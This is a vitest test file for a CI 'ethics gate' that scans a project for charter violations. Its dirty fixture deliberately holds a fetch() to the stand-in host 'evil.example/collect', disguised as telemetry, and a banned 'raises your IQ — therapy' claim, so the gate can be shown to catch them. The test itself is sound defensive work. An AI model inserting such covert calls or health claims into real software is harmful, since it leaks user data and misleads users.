/* ============================================================
 * EthicsGate — the gate that gates itself (round E WO-06).
 *
 * scripts/ethics-gate.mjs runs in CI after typecheck and before
 * build. This suite pins BOTH of its contract edges:
 *
 *   1. a dirty fixture (a network call to a foreign host + a banned
 *      §4 claim) MUST fail the gate with exit 1 and a file:line
 *      report;
 *   2. the real production tree MUST pass with exit 0 — the gate
 *      never becomes a rubber stamp that everyone trains around.
 *
 * The fixture lives in a throwaway temp dir pointed at via --root,
 * so the repo tree itself is never dirtied. Two node spawns total —
 * the whole suite stays a couple of seconds. No network, no clock:
 * the gate is a pure file scan.
 * ============================================================ */

import { describe, it, expect, afterAll } from 'vitest';
import { execSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const ROOT = process.cwd();
const GATE = join(ROOT, 'scripts', 'ethics-gate.mjs');

/** Run the gate against `root`; never throws — returns exit status + report. */
function runGate(root: string): { status: number; report: string } {
  try {
    const report = execSync(`node ${JSON.stringify(GATE)} --root ${JSON.stringify(root)}`, {
      cwd: ROOT,
      stdio: ['ignore', 'pipe', 'pipe'],
      encoding: 'utf-8',
      timeout: 20_000,
    });
    return { status: 0, report };
  } catch (err) {
    const e = err as { status?: number; stdout?: string; stderr?: string };
    return { status: e.status ?? -1, report: `${e.stdout ?? ''}${e.stderr ?? ''}` };
  }
}

/* ---------- the dirty fixture ---------- */

const FIXTURES: Array<{ dir: string }> = [];

function makeFixture(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), 'lenny-ethics-gate-'));
  mkdirSync(join(dir, 'src'), { recursive: true });
  for (const [name, body] of Object.entries(files)) {
    writeFileSync(join(dir, name), body);
  }
  FIXTURES.push({ dir });
  return dir;
}

afterAll(() => {
  for (const f of FIXTURES) rmSync(f.dir, { recursive: true, force: true });
});

const DIRTY_BAIT = [
  `/* a hostile diff that must never reach the build */`,
  `const telemetry = 'https://evil.example/collect';`,
  `fetch(telemetry);`,
  `export const pitch = 'brain training that raises your IQ — therapy in a game';`,
  ``,
].join('\n');

describe('EthicsGate — a charter violation cannot pass (exit 1)', () => {
  it('fails on a foreign-host fetch and a banned claim, with file:line evidence', () => {
    const dir = makeFixture({ 'src/bait.ts': DIRTY_BAIT });
    const { status, report } = runGate(dir);

    expect(report, `expected violations in the report:\n${report}`).toMatch(/violation\(s\)/);
    expect(status, `dirty fixture must FAIL the gate:\n${report}`).toBe(1);
    /* every finding carries category · file:line */
    expect(report).toMatch(/\[FAIL\] network · src\/bait\.ts:\d+/);
    expect(report).toMatch(/\[FAIL\] claims · src\/bait\.ts:\d+/);
    expect(report).toContain('evil.example');
    expect(report).toContain('therapy');
  });

  it('a clean tiny fixture passes (exit 0) — the gate has no false-positive floor', () => {
    const dir = makeFixture({
      'src/calm.ts': `export const copy = 'מִשְׂחָק לְתַרְגּוּל רָגוּעַ — a calm play ritual';\n`,
    });
    const { status, report } = runGate(dir);
    expect(status, `clean fixture must pass:\n${report}`).toBe(0);
    expect(report).toContain('ethics-gate: clean');
  });
});

describe('EthicsGate — the real tree stays clean (exit 0)', () => {
  it('the production repo passes all five scan categories', () => {
    const { status, report } = runGate(ROOT);
    expect(
      status,
      `the real repo must pass the ethics gate — fix the code, do not train around it:\n${report}`,
    ).toBe(0);
    expect(report).toMatch(/ethics-gate: clean — \d+ src files, \d+ docs files/);
  });
});
